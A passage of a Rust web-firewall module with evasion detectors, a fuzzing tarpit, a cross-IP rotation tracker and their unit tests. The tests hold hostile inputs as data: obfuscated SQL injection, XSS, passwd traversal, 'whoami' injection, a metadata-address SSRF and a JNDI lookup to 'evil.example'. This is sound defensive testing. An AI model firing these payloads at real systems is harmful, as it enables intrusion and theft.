                format!("query:{key}"),
                format!(
                    "HTTP Parameter Pollution on sensitive parameter '{key}' ({} occurrences)",
                    values.len()
                ),
            ));
        }

        let mut matched_meta: Option<&'static str> = None;
        for raw_val in values {
            if let Some(m) = match_any(raw_val, HPP_METACHARS) {
                matched_meta = Some(m);
                break;
            }
            let norm_val = normalize_evasion(raw_val);
            if let Some(m) = match_any(&norm_val, HPP_METACHARS) {
                matched_meta = Some(m);
                break;
            }
        }

        if let Some(meta) = matched_meta {
            findings.push(EvasionFinding::new(
                RULE_HPP_METACHAR,
                "hpp-metachar-duplicate",
                "hpp",
                5,
                format!("query:{key}"),
                format!(
                    "HTTP Parameter Pollution on '{key}' ({} occurrences) with metacharacter '{meta}'",
                    values.len()
                ),
            ));
        }
    }

    findings
}

fn extract_query_slice(target_or_query: &str) -> Option<&str> {
    let without_frag = target_or_query
        .split_once('#')
        .map_or(target_or_query, |(before, _)| before);

    if let Some((_, q)) = without_frag.split_once('?') {
        return Some(q);
    }
    if without_frag.starts_with('/') || without_frag.contains("://") {
        return None;
    }
    Some(without_frag)
}

// ============================================================================
// 5. Adaptive / Blind-Fuzzing Detector & Progressive Tarpit
// ============================================================================

/// Returns a progressive, bounded tarpit delay in milliseconds based on strike count.
///
/// Progression: `0 -> 0ms`, `1 -> 150ms`, `2 -> 400ms`, `3 -> 1000ms`, `4+ -> 2000ms`.
pub fn tarpit_delay_ms(strikes: u32) -> u64 {
    match strikes {
        0 => 0,
        1 => 150,
        2 => 400,
        3 => 1000,
        _ => 2000,
    }
}

/// Normalizes a concrete request path into an endpoint template by collapsing
/// numeric IDs, UUIDs, and long hex tokens into `:id`.
pub fn normalize_endpoint_template(path: &str) -> String {
    let clean = path.split_once('?').map_or(path, |(p, _)| p);
    let mut out = Vec::new();

    for seg in clean.split('/') {
        if seg.is_empty() {
            continue;
        }
        let is_numeric = seg.bytes().all(|b| b.is_ascii_digit());
        let is_uuid = seg.len() == 36
            && seg.as_bytes()[8] == b'-'
            && seg.as_bytes()[13] == b'-'
            && seg.as_bytes()[18] == b'-'
            && seg.as_bytes()[23] == b'-'
            && seg.bytes().all(|b| b.is_ascii_hexdigit() || b == b'-');
        let is_long_hex = seg.len() >= 16 && seg.bytes().all(|b| b.is_ascii_hexdigit());

        if is_numeric || is_uuid || is_long_hex {
            out.push(":id");
        } else {
            out.push(seg);
        }
    }

    format!("/{}", out.join("/"))
}

/// Decision returned by [`FuzzTracker::record`].
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct FuzzVerdict {
    pub flagged: bool,
    pub strikes: u32,
    pub tarpit_ms: u64,
    pub request_count: usize,
    pub distinct_sizes: usize,
    pub error_ratio_pct: usize,
    pub finding: Option<EvasionFinding>,
}

#[derive(Debug, Clone, Copy)]
struct FuzzSample {
    ts_unix: u64,
    status_code: u16,
    response_len: usize,
    had_error_or_delta: bool,
}

#[derive(Debug, Default)]
struct FuzzState {
    windows: HashMap<(String, String), VecDeque<FuzzSample>>,
    strikes: HashMap<String, (u32, u64)>,
}

/// Thread-safe sliding-window detector for adaptive / boolean-blind fuzzing and
/// AI pentest feedback loops, paired with progressive tarpit calculation.
#[derive(Debug)]
pub struct FuzzTracker {
    window_secs: u64,
    threshold: usize,
    min_distinct_sizes: usize,
    error_ratio_pct: usize,
    state: Mutex<FuzzState>,
}

impl Default for FuzzTracker {
    fn default() -> Self {
        Self::new()
    }
}

impl FuzzTracker {
    /// Creates a `FuzzTracker` with default thresholds (`60s` window, `12` hits,
    /// `4` distinct response sizes, `50%` error ratio).
    pub fn new() -> Self {
        Self {
            window_secs: DEFAULT_FUZZ_WINDOW_SECS,
            threshold: DEFAULT_FUZZ_THRESHOLD,
            min_distinct_sizes: DEFAULT_FUZZ_DISTINCT_SIZES,
            error_ratio_pct: DEFAULT_FUZZ_ERROR_RATIO_PCT,
            state: Mutex::new(FuzzState::default()),
        }
    }

    /// Creates a `FuzzTracker` with custom window and hit-count threshold.
    #[allow(dead_code)]
    pub fn with_config(window_secs: u64, threshold: usize) -> Self {
        Self {
            window_secs: window_secs.max(1),
            threshold: threshold.max(1),
            min_distinct_sizes: DEFAULT_FUZZ_DISTINCT_SIZES,
            error_ratio_pct: DEFAULT_FUZZ_ERROR_RATIO_PCT,
            state: Mutex::new(FuzzState::default()),
        }
    }

    /// Records a single actor request/response observation for `(actor, endpoint_template)`
    /// and evaluates whether adaptive/blind fuzzing is occurring.
    pub fn record(
        &self,
        actor: &str,
        endpoint_template: &str,
        now_unix: u64,
        status_code: u16,
        response_len: usize,
        had_error_or_delta: bool,
    ) -> FuzzVerdict {
        let mut guard = self.state.lock().unwrap_or_else(|e| e.into_inner());
        let cutoff = now_unix.saturating_sub(self.window_secs);

        if guard.windows.len() >= MAX_TRACKED_KEYS {
            guard.windows.retain(|_, q| {
                while q.front().is_some_and(|s| s.ts_unix < cutoff) {
                    q.pop_front();
                }
                !q.is_empty()
            });
            let strike_cutoff = now_unix.saturating_sub(self.window_secs.saturating_mul(5));
            guard.strikes.retain(|_, (_, last)| *last >= strike_cutoff);
        }

        let key = (actor.to_string(), endpoint_template.to_string());
        let queue = guard.windows.entry(key).or_default();
        while queue.front().is_some_and(|s| s.ts_unix < cutoff) {
            queue.pop_front();
        }
        queue.push_back(FuzzSample {
            ts_unix: now_unix,
            status_code,
            response_len,
            had_error_or_delta,
        });

        let request_count = queue.len();
        let mut size_set = HashSet::new();
        let mut error_count = 0usize;
        for sample in queue.iter() {
            size_set.insert(sample.response_len);
            if sample.status_code >= 400 || sample.had_error_or_delta {
                error_count += 1;
            }
        }
        let distinct_sizes = size_set.len();
        let error_ratio_pct = (error_count * 100).checked_div(request_count).unwrap_or(0);

        let high_variance = distinct_sizes >= self.min_distinct_sizes;
        let high_errors =
            request_count > 0 && error_count * 100 >= request_count * self.error_ratio_pct;
        let flagged = request_count >= self.threshold && (high_variance || high_errors);

        let strike_decay_cutoff = now_unix.saturating_sub(self.window_secs.saturating_mul(5));
        let strikes = if flagged {
            let entry = guard
                .strikes
                .entry(actor.to_string())
                .or_insert((0, now_unix));
            if entry.1 < strike_decay_cutoff {
                entry.0 = 0;
            }
            entry.0 = entry.0.saturating_add(1);
            entry.1 = now_unix;
            entry.0
        } else {
            guard
                .strikes
                .get(actor)
                .filter(|(_, last)| *last >= strike_decay_cutoff)
                .map_or(0, |(s, _)| *s)
        };

        let tarpit_ms = if flagged { tarpit_delay_ms(strikes) } else { 0 };
        let finding = if flagged {
            Some(EvasionFinding::new(
                RULE_ADAPTIVE_FUZZ,
                "adaptive-fuzz",
                "fuzz",
                5,
                format!("actor:{actor}@{endpoint_template}"),
                format!(
                    "adaptive/blind fuzzing detected: {request_count} hits in {}s ({distinct_sizes} distinct sizes, {error_ratio_pct}% error/delta ratio, strike #{strikes}, tarpit {tarpit_ms}ms)",
                    self.window_secs
                ),
            ))
        } else {
            None
        };

        FuzzVerdict {
            flagged,
            strikes,
            tarpit_ms,
            request_count,
            distinct_sizes,
            error_ratio_pct,
            finding,
        }
    }

    /// Returns the current strike count for `actor`.
    #[allow(dead_code)]
    pub fn strikes_for(&self, actor: &str) -> u32 {
        let guard = self.state.lock().unwrap_or_else(|e| e.into_inner());
        guard.strikes.get(actor).map_or(0, |(s, _)| *s)
    }
}

// ============================================================================
// 6. Cross-IP Attacker Session Fingerprint & Distributed Rotation Tracker
// ============================================================================

/// Computes a deterministic 64-bit FNV-1a hash.
pub fn fnv1a_64(data: &[u8]) -> u64 {
    let mut hash = FNV1A_OFFSET_BASIS;
    for &b in data {
        hash ^= u64::from(b);
        hash = hash.wrapping_mul(FNV1A_PRIME);
    }
    hash
}

/// Formats a 64-bit FNV-1a hash as 16 lowercase hexadecimal characters.
pub fn fnv1a_64_hex(data: &[u8]) -> String {
    format!("{:016x}", fnv1a_64(data))
}

/// Normalizes a `User-Agent` header into a stable client/tool family identifier.
pub fn normalize_ua_family(ua: &str) -> String {
    let lower = ua.trim().to_ascii_lowercase();
    if lower.is_empty() {
        return "empty".to_string();
    }

    const KNOWN_FAMILIES: &[(&str, &str)] = &[
        ("sqlmap", "sqlmap"),
        ("nuclei", "nuclei"),
        ("ffuf", "ffuf"),
        ("gobuster", "gobuster"),
        ("feroxbuster", "feroxbuster"),
        ("nikto", "nikto"),
        ("wpscan", "wpscan"),
        ("headlesschrome", "headlesschrome"),
        ("playwright", "playwright"),
        ("puppeteer", "puppeteer"),
        ("selenium", "selenium"),
        ("python-requests", "python-requests"),
        ("python-httpx", "python-httpx"),
        ("python-urllib", "python-urllib"),
        ("aiohttp", "aiohttp"),
        ("go-http-client", "go-http-client"),
        ("curl/", "curl"),
        ("wget/", "wget"),
        ("axios/", "axios"),
        ("node-fetch", "node-fetch"),
        ("undici", "undici"),
        ("okhttp", "okhttp"),
        ("edg/", "edge"),
        ("edge/", "edge"),
        ("opr/", "opera"),
        ("opera", "opera"),
        ("firefox/", "firefox"),
        ("chrome/", "chrome"),
        ("crios/", "chrome"),
        ("safari/", "safari"),
    ];

    for &(needle, family) in KNOWN_FAMILIES {
        if lower.contains(needle) {
            return family.to_string();
        }
    }

    lower
        .split(|c: char| c == '/' || c.is_whitespace())
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("unknown")
        .to_string()
}

/// Deterministic cross-IP session fingerprint derived from HTTP request
/// metadata (`ordered header names`, normalized `User-Agent` family,
/// `Accept-Language`, and hashed `Cookie`/`Authorization` material).
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct SessionFingerprint {
    pub id: String,
    pub header_order: Vec<String>,
    pub ua_family: String,
    pub accept_language: String,
    pub session_hash: String,
}

impl SessionFingerprint {
    /// Builds a deterministic FNV-1a 64-bit hex [`SessionFingerprint`] from
    /// ordered HTTP `(name, value)` headers.
    pub fn from_headers<K, V>(headers: &[(K, V)]) -> Self
    where
        K: AsRef<str>,
        V: AsRef<str>,
    {
        let mut header_order = Vec::with_capacity(headers.len());
        let mut ua_raw = "";
        let mut accept_lang = String::new();
        let mut session_material = Vec::new();

        for (raw_k, raw_v) in headers {
            let k = raw_k.as_ref().trim().to_ascii_lowercase();
            let v = raw_v.as_ref().trim();
            header_order.push(k.clone());

            match k.as_str() {
                "user-agent" if ua_raw.is_empty() => ua_raw = v,
                "accept-language" if accept_lang.is_empty() => {
                    accept_lang = v.to_ascii_lowercase();
                }
                "cookie" if !v.is_empty() => {
                    session_material.push(format!("c:{v}"));
                }
                "authorization" if !v.is_empty() => {
                    session_material.push(format!("a:{v}"));
                }
                _ => {}
            }
        }

        let ua_family = normalize_ua_family(ua_raw);
        let session_hash = if session_material.is_empty() {
            "none".to_string()
        } else {
            fnv1a_64_hex(session_material.join("|").as_bytes())
        };

        let composite = format!(
            "{}\x1f{}\x1f{}\x1f{}",
            header_order.join(","),
            ua_family,
            accept_lang,
            session_hash
        );
        let id = fnv1a_64_hex(composite.as_bytes());

        Self {
            id,
            header_order,
            ua_family,
            accept_language: accept_lang,
            session_hash,
        }
    }
}

/// Kill-chain progression stage tracked per session fingerprint.
#[derive(Serialize, Deserialize, Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
#[serde(rename_all = "lowercase")]
pub enum AttackStage {
    Benign,
    Recon,
    Probe,
    Exploit,
}

/// Maps evasion findings into an [`AttackStage`] for [`CrossIpTracker`].
pub fn classify_stage(findings: &[EvasionFinding]) -> AttackStage {
    let mut stage = AttackStage::Benign;
    for f in findings {
        let candidate = match f.category.as_str() {
            "sqli" | "xss" | "lfi" | "cmdi" | "ssti" | "ssrf" | "jndi" | "bypass" => {
                AttackStage::Exploit
            }
            "hpp" | "fuzz" => AttackStage::Probe,
            "graphql" => {
                if f.tag == "graphql-introspection" {
                    AttackStage::Recon
                } else {
                    AttackStage::Probe
                }
            }
            _ => AttackStage::Recon,
        };
        if candidate > stage {
            stage = candidate;
        }
    }
    stage
}

/// Decision returned by [`CrossIpTracker::record`].
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Eq)]
pub struct RotationVerdict {
    pub fingerprint_id: String,
    pub flagged: bool,
    pub distinct_ips: usize,
    pub distinct_attack_ips: usize,
    pub stage_progression: Vec<AttackStage>,
    pub escalated: bool,
    pub finding: Option<EvasionFinding>,
}

#[derive(Debug, Clone)]
struct RotationEvent {
    ts_unix: u64,
    ip: String,
    stage: AttackStage,
}

/// Thread-safe tracker correlating requests sharing a [`SessionFingerprint`]
/// across rotating source IPs and detecting `recon -> probe -> exploit`
/// progression.
#[derive(Debug)]
pub struct CrossIpTracker {
    window_secs: u64,
    min_distinct_ips: usize,
    entries: Mutex<HashMap<String, VecDeque<RotationEvent>>>,
}

impl Default for CrossIpTracker {
    fn default() -> Self {
        Self::new()
    }
}

impl CrossIpTracker {
    /// Creates a `CrossIpTracker` with default thresholds (`300s` window, `3`
    /// distinct IPs).
    pub fn new() -> Self {
        Self {
            window_secs: DEFAULT_ROTATION_WINDOW_SECS,
            min_distinct_ips: DEFAULT_ROTATION_MIN_IPS,
            entries: Mutex::new(HashMap::new()),
        }
    }

    /// Creates a `CrossIpTracker` with custom window and distinct-IP threshold.
    #[allow(dead_code)]
    pub fn with_config(window_secs: u64, min_distinct_ips: usize) -> Self {
        Self {
            window_secs: window_secs.max(1),
            min_distinct_ips: min_distinct_ips.max(2),
            entries: Mutex::new(HashMap::new()),
        }
    }

    /// Records an observation for `fingerprint` from `client_ip` at `stage`,
    /// returning a [`RotationVerdict`] flagging `distributed-rotation` when
    /// rotating IPs carry correlated attack stages.
    pub fn record(
        &self,
        fingerprint: &SessionFingerprint,
        client_ip: &str,
        stage: AttackStage,
        now_unix: u64,
    ) -> RotationVerdict {
        let mut guard = self.entries.lock().unwrap_or_else(|e| e.into_inner());
        let cutoff = now_unix.saturating_sub(self.window_secs);

        if guard.len() >= MAX_TRACKED_KEYS {
            guard.retain(|_, q| {
                while q.front().is_some_and(|ev| ev.ts_unix < cutoff) {
                    q.pop_front();
                }
                !q.is_empty()
            });
        }

        let queue = guard.entry(fingerprint.id.clone()).or_default();
        while queue.front().is_some_and(|ev| ev.ts_unix < cutoff) {
            queue.pop_front();
        }
        queue.push_back(RotationEvent {
            ts_unix: now_unix,
            ip: client_ip.to_string(),
            stage,
        });

        let mut all_ips: HashSet<&str> = HashSet::new();
        let mut attack_ips: HashSet<&str> = HashSet::new();
        let mut stage_progression: Vec<AttackStage> = Vec::new();
        let mut escalated = false;
        let mut max_seen_stage = AttackStage::Benign;

        for ev in queue.iter() {
            all_ips.insert(ev.ip.as_str());
            if ev.stage != AttackStage::Benign {
                attack_ips.insert(ev.ip.as_str());
                if max_seen_stage != AttackStage::Benign && ev.stage > max_seen_stage {
                    escalated = true;
                }
                if ev.stage > max_seen_stage {
                    max_seen_stage = ev.stage;
                }
                if !stage_progression.contains(&ev.stage) {
                    stage_progression.push(ev.stage);
                }
            }
        }

        let distinct_ips = all_ips.len();
        let distinct_attack_ips = attack_ips.len();
        let required_attack_ips = self.min_distinct_ips.min(2);
        let flagged =
            distinct_ips >= self.min_distinct_ips && distinct_attack_ips >= required_attack_ips;

        let finding = if flagged {
            let stages_str = stage_progression
                .iter()
                .map(|s| match s {
                    AttackStage::Benign => "benign",
                    AttackStage::Recon => "recon",
                    AttackStage::Probe => "probe",
                    AttackStage::Exploit => "exploit",
                })
                .collect::<Vec<_>>()
                .join("->");
            let score = if escalated || max_seen_stage == AttackStage::Exploit {
                5
            } else {
                4
            };
            Some(EvasionFinding::new(
                RULE_DISTRIBUTED_ROTATION,
                "distributed-rotation",
                "rotation",
                score,
                format!("fingerprint:{}", fingerprint.id),
                format!(
                    "distributed IP rotation detected: fingerprint {} observed across {} IPs ({} suspicious, stages: {})",
                    fingerprint.id, distinct_ips, distinct_attack_ips, stages_str
                ),
            ))
        } else {
            None
        };

        RotationVerdict {
            fingerprint_id: fingerprint.id.clone(),
            flagged,
            distinct_ips,
            distinct_attack_ips,
            stage_progression,
            escalated,
            finding,
        }
    }
}

/// Convenience helper running all stateless request evasion detectors
/// (headers/cookies, GraphQL, and HPP) in a single pass.
pub fn inspect_request_stateless<K, V>(
    target: &str,
    headers: &[(K, V)],
    body: &str,
    graphql_limits: &GraphqlLimits,
) -> Vec<EvasionFinding>
where
    K: AsRef<str>,
    V: AsRef<str>,
{
    let mut findings = inspect_headers_and_cookies(headers);
    findings.extend(inspect_graphql(target, body, graphql_limits));
    findings.extend(inspect_hpp(target));
    findings
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use std::fmt::Write as _;

    use super::*;

    // ---- 1. Obfuscation Normalizer tests ----

    #[test]
    fn normalize_decodes_triple_percent_encoding() {
        // %252527 -> %2527 -> %27 -> '
        let raw = "%252527%252520OR%2525201%25253D1--";
        assert_eq!(normalize_evasion(raw), "' or 1=1--");
    }

    #[test]
    fn normalize_strips_sql_inline_and_version_comments() {
        assert_eq!(
            normalize_evasion("1 UNION/**/SELECT 1,2,3"),
            "1 union select 1,2,3"
        );
        assert_eq!(
            normalize_evasion("1/*!50000UNION*//*!50000SELECT*/user,pass"),
            "1 union select user,pass"
        );
        assert_eq!(
            normalize_evasion("1/*comment*/OR/*another*/1=1"),
            "1 or 1=1"
        );
    }

    #[test]
    fn normalize_collapses_tabs_newlines_nuls_and_fullwidth_ascii() {
        let fullwidth_xss = "\u{FF1C}ScRiPt\u{FF1E}alert\u{FF08}1\u{FF09}\u{FF1C}/script\u{FF1E}";
        assert_eq!(
            normalize_evasion(fullwidth_xss),
            "<script>alert(1)</script>"
        );

        let percent_encoded_fullwidth = "%EF%BC%9Cscript%EF%BC%9E";
        assert_eq!(normalize_evasion(percent_encoded_fullwidth), "<script>");

        let messy = "  UNION\t\n\r\0  SELECT\t\0*\nFROM users  ";
        assert_eq!(normalize_evasion(messy), "union select * from users");
    }

    #[test]
    fn normalize_preserves_benign_text() {
        assert_eq!(normalize_evasion("hello world 2026"), "hello world 2026");
        assert_eq!(
            normalize_evasion("Accept: */*, image/*"),
            "accept: */*, image/*"
        );
    }

    // ---- 2. Deep Header & Cookie Inspection tests ----

    #[test]
    fn cookie_sqli_obfuscated_is_detected() {
        let headers = [(
            "Cookie",
            "session=abc123; tracking=1%2520UNION%2F%2A%2A%2FSELECT%201,2,3",
        )];
        let findings = inspect_headers_and_cookies(&headers);
        assert!(
            findings
                .iter()
                .any(|f| f.tag == "cookie-sqli" && f.location == "cookie:tracking"),
            "expected cookie-sqli finding, got: {findings:?}"
        );
    }

    #[test]
    fn cookie_xss_lfi_cmdi_ssti_ssrf_all_detected() {
        let headers = [(
            "Cookie",
            concat!(
                "c1=%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E; ",
                "c2=..%252f..%252fetc%252fpasswd; ",
                "c3=foo%3Bwhoami; ",
                "c4={{7*7}}; ",
                "c5=http://169.254.169.254/latest/meta-data/"
            ),
        )];
        let findings = inspect_headers_and_cookies(&headers);
        let tags: HashSet<&str> = findings.iter().map(|f| f.tag.as_str()).collect();
        for expected in [
            "cookie-xss",
            "cookie-lfi",
            "cookie-cmdi",
            "cookie-ssti",
            "cookie-ssrf",
        ] {
            assert!(
                tags.contains(expected),
                "missing expected tag '{expected}' in {tags:?}"
            );
        }
    }

    #[test]
    fn headers_403_bypass_and_host_ssrf_detected() {
        let headers = [
            ("X-Original-URL", "/admin/users"),
            ("X-Rewrite-URL", "/.env"),
            ("X-Custom-IP-Authorization", "127.0.0.1"),
            ("X-Forwarded-Host", "169.254.169.254"),
            ("X-Host", "trusted.com@evil.example"),
            ("Forwarded", "for=198.51.100.1;host=localhost"),
        ];
        let findings = inspect_headers_and_cookies(&headers);
        let bypass_count = findings
            .iter()
            .filter(|f| f.tag == "header-403-bypass")
            .count();
        let ssrf_count = findings
            .iter()
            .filter(|f| f.tag == "header-host-ssrf")
            .count();
        assert_eq!(bypass_count, 3, "findings: {findings:?}");
        assert_eq!(ssrf_count, 3, "findings: {findings:?}");
    }

    #[test]
    fn host_header_whitespace_injection_detected() {
        let headers = [("X-Forwarded-Host", "example.com evil.com")];
        let findings = inspect_headers_and_cookies(&headers);
        assert!(findings.iter().any(|f| f.tag == "header-host-ssrf"));
    }

    #[test]
    fn header_embedded_sqli_xss_cmdi_jndi_in_referer_and_ua() {
        let headers = [
            (
                "Referer",
                "https://example.com/?q=1/*!50000UNION*//*!50000SELECT*/1",
            ),
            (
                "User-Agent",
                "${jndi:ldap://evil.example/a} <script>alert(1)</script> $(whoami)",
            ),
        ];
        let findings = inspect_headers_and_cookies(&headers);
        let tags: HashSet<&str> = findings.iter().map(|f| f.tag.as_str()).collect();
        for expected in ["header-sqli", "header-jndi", "header-xss", "header-cmdi"] {
            assert!(tags.contains(expected), "missing {expected} in {tags:?}");
        }
    }

    #[test]
    fn clean_benign_headers_and_cookies_have_zero_findings() {
        let headers = [
            ("Host", "api.example.com"),
            (
                "User-Agent",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            ),
            ("Accept", "text/html,application/xhtml+xml,*/*;q=0.8"),
            ("Accept-Language", "en-US,en;q=0.9"),
            (
                "Referer",
                "https://app.example.com/dashboard?tab=billing&page=2",
            ),
            (
                "Cookie",
                "session_id=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI0MiJ9.abc123; _ga=GA1.2.123456.789012; theme=dark",
            ),
            ("X-Forwarded-Host", "app.example.com"),
            (
                "Forwarded",
                "for=203.0.113.42;proto=https;host=app.example.com",
            ),
        ];
        let findings = inspect_headers_and_cookies(&headers);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
    }

    // ---- 3. GraphQL Abuse Guard tests ----

    #[test]
    fn graphql_batch_flood_detected() {
        let batch = serde_json::json!([
            {"query": "{ ping }"},
            {"query": "{ ping }"},
            {"query": "{ ping }"},
            {"query": "{ ping }"},
            {"query": "{ ping }"},
            {"query": "{ ping }"}
        ])
        .to_string();
        let findings = inspect_graphql("/graphql", &batch, &GraphqlLimits::default());
        assert!(findings.iter().any(|f| f.tag == "graphql-batch-flood"));
    }

    #[test]
    fn graphql_excessive_depth_detected() {
        let deep = format!(
            "{{\"query\": \"{}\"}}",
            "{ a ".repeat(14) + "id" + &" }".repeat(14)
        );
        let findings = inspect_graphql("/api/graphql", &deep, &GraphqlLimits::default());
        assert!(findings.iter().any(|f| f.tag == "graphql-depth-exceeded"));
    }

    #[test]
    fn graphql_alias_amplification_detected() {
        let mut fields = String::new();
        for i in 0..16 {
            let _ = write!(fields, "a{i}: login(u: \"x\") {{ ok }} ");
        }
        let body = serde_json::json!({ "query": format!("query {{ {fields} }}") }).to_string();
        let findings = inspect_graphql("/graphql", &body, &GraphqlLimits::default());
        assert!(
            findings
                .iter()
                .any(|f| f.tag == "graphql-alias-amplification"),
            "findings: {findings:?}"
        );
    }

    #[test]
    fn graphql_introspection_detected_but_typename_is_benign() {
        let probe = r#"{"query": "query IntrospectionQuery { __schema { types { name } } }"}"#;
        let findings = inspect_graphql("/graphql", probe, &GraphqlLimits::default());
        assert!(findings.iter().any(|f| f.tag == "graphql-introspection"));

        let type_probe = r#"{"query": "{ __type(name: \"User\") { fields { name } } }"}"#;
        let findings2 = inspect_graphql("/graphql", type_probe, &GraphqlLimits::default());
        assert!(findings2.iter().any(|f| f.tag == "graphql-introspection"));

        // Benign Apollo-style query using __typename and many arguments (not aliases)
        let benign = serde_json::json!({
            "operationName": "GetUser",
            "query": "query GetUser($id: ID!, $limit: Int) { user(id: $id, limit: $limit, filter: { a: 1, b: 2, c: 3, d: 4, e: 5, f: 6, g: 7, h: 8, i: 9, j: 10, k: 11, l: 12, m: 13, n: 14, o: 15, p: 16 }) { __typename id name note(text: \"{{{{{{{{{{{{{{{{\") } }"
        })
        .to_string();
        let benign_findings = inspect_graphql("/graphql", &benign, &GraphqlLimits::default());
        assert!(
            benign_findings.is_empty(),
            "benign GraphQL query should not trigger findings: {benign_findings:?}"
        );
    }

    // ---- 4. HTTP Parameter Pollution (HPP) tests ----

    #[test]
    fn hpp_detects_sensitive_duplicates_and_metachar_injection() {
        let sqli_hpp = inspect_hpp("/items?id=1&id=2' UNION SELECT 1,2--");
        assert!(sqli_hpp.iter().any(|f| f.tag == "hpp-sensitive-duplicate"));
        assert!(sqli_hpp.iter().any(|f| f.tag == "hpp-metachar-duplicate"));

        let priv_hpp = inspect_hpp("/profile?role=user&role=admin");
        assert!(priv_hpp.iter().any(|f| f.tag == "hpp-sensitive-duplicate"));

        // Non-sensitive duplicate key with encoded metacharacter
        let meta_hpp = inspect_hpp("/search?sort=asc&sort=desc%3Bdrop");
        assert!(meta_hpp.iter().any(|f| f.tag == "hpp-metachar-duplicate"));
    }

    #[test]
    fn hpp_allows_clean_queries_and_benign_multi_value_filters() {
        assert!(inspect_hpp("/items?id=42&role=user&next=/home").is_empty());
        assert!(inspect_hpp("/products?tag=rust&tag=security&color=red&color=blue").is_empty());
        assert!(inspect_hpp("/healthz").is_empty());
    }

    // ---- 5. Adaptive / Blind-Fuzzing & Tarpit tests ----

    #[test]
    fn tarpit_delay_ms_progresses_and_caps_at_2000() {
        assert_eq!(tarpit_delay_ms(0), 0);
        assert_eq!(tarpit_delay_ms(1), 150);
        assert_eq!(tarpit_delay_ms(2), 400);
        assert_eq!(tarpit_delay_ms(3), 1000);
        assert_eq!(tarpit_delay_ms(4), 2000);
        assert_eq!(tarpit_delay_ms(99), 2000);
    }

    #[test]
    fn fuzz_tracker_flags_blind_size_variance_and_high_error_ratio() {
        let tracker = FuzzTracker::new();
        let endpoint = normalize_endpoint_template("/api/users/42");
        assert_eq!(endpoint, "/api/users/:id");

        // Boolean-blind SQLi: 200 OK responses with 4+ distinct body sizes
        let sizes = [
            1024, 1024, 412, 1024, 890, 412, 1500, 1024, 412, 890, 1500, 1024,
        ];
        let mut last = None;
        for (i, &sz) in sizes.iter().enumerate() {
            last = Some(tracker.record("198.51.100.5", &endpoint, 1000 + i as u64, 200, sz, false));
        }
        let verdict = last.expect("verdict present");
        assert!(verdict.flagged, "expected adaptive-fuzz flag: {verdict:?}");
        assert_eq!(verdict.strikes, 1);
        assert_eq!(verdict.tarpit_ms, 150);
        assert_eq!(
            verdict.finding.as_ref().map(|f| f.tag.as_str()),
            Some("adaptive-fuzz")
        );

        // Next hit escalates strike & tarpit
        let verdict2 = tracker.record("198.51.100.5", &endpoint, 1015, 200, 412, false);
        assert!(verdict2.flagged);
        assert_eq!(verdict2.strikes, 2);
        assert_eq!(verdict2.tarpit_ms, 400);

        // High 4xx/5xx error ratio even with identical response size
        let mut err_last = None;
        for i in 0..12u64 {
            let status = if i.is_multiple_of(2) { 400 } else { 500 };
            err_last =
                Some(tracker.record("198.51.100.9", "/api/login", 2000 + i, status, 64, false));
        }
        let err_verdict = err_last.expect("verdict present");
        assert!(err_verdict.flagged);
        assert_eq!(err_verdict.error_ratio_pct, 100);
    }

    #[test]
    fn fuzz_tracker_does_not_flag_benign_polling() {
        let tracker = FuzzTracker::new();
        for i in 0..25u64 {
            let v = tracker.record("203.0.113.10", "/api/status", 5000 + i, 200, 128, false);
            assert!(!v.flagged, "benign polling should never flag: {v:?}");
            assert_eq!(v.tarpit_ms, 0);
        }
    }

    // ---- 6. Cross-IP Session Fingerprint & Rotation Tracker tests ----

    #[test]
    fn session_fingerprint_is_deterministic_across_ips() {
        let h1 = [
            ("Host", "target.example"),
            ("User-Agent", "python-requests/2.32.3"),
            ("Accept-Language", "en-US,en;q=0.9"),
            ("Cookie", "sid=attacker-session-xyz"),
        ];
        let h2 = [
            ("Host", "target.example"),
            ("User-Agent", "python-requests/2.31.0"),
            ("Accept-Language", "en-US,en;q=0.9"),
            ("Cookie", "sid=attacker-session-xyz"),
        ];
        let fp1 = SessionFingerprint::from_headers(&h1);
        let fp2 = SessionFingerprint::from_headers(&h2);
        assert_eq!(fp1.id.len(), 16);
        assert_eq!(fp1.ua_family, "python-requests");
        assert_eq!(fp1.id, fp2.id);
    }

    #[test]
    fn cross_ip_tracker_flags_residential_proxy_rotation_with_stage_progression() {
        let tracker = CrossIpTracker::new();
        let headers = [
            ("Host", "target.example"),
            ("User-Agent", "Mozilla/5.0 Chrome/131.0.0.0 Safari/537.36"),
            ("Accept-Language", "en-US"),
            ("Authorization", "Bearer rotated-agent-token"),
        ];
        let fp = SessionFingerprint::from_headers(&headers);

        let v1 = tracker.record(&fp, "198.51.100.1", AttackStage::Recon, 10_000);
        assert!(!v1.flagged);

        let v2 = tracker.record(&fp, "198.51.100.2", AttackStage::Probe, 10_010);
        assert!(!v2.flagged);

        let v3 = tracker.record(&fp, "198.51.100.3", AttackStage::Exploit, 10_020);
        assert!(v3.flagged, "expected distributed-rotation flag: {v3:?}");
        assert_eq!(v3.distinct_ips, 3);
        assert!(v3.escalated);
        assert_eq!(
            v3.stage_progression,
            vec![AttackStage::Recon, AttackStage::Probe, AttackStage::Exploit]
        );
        assert_eq!(
            v3.finding.as_ref().map(|f| f.tag.as_str()),
            Some("distributed-rotation")
        );
    }

    #[test]
    fn cross_ip_tracker_ignores_benign_multi_ip_nat_users() {
        let tracker = CrossIpTracker::new();
        let headers = [
            ("Host", "app.example"),
            ("User-Agent", "Mozilla/5.0 Firefox/133.0"),
            ("Accept-Language", "th-TH,th;q=0.9,en;q=0.8"),
        ];
        let fp = SessionFingerprint::from_headers(&headers);

        for (i, ip) in ["203.0.113.1", "203.0.113.2", "203.0.113.3", "203.0.113.4"]
            .iter()
            .enumerate()
        {
            let v = tracker.record(&fp, ip, AttackStage::Benign, 20_000 + i as u64);
            assert!(
                !v.flagged,
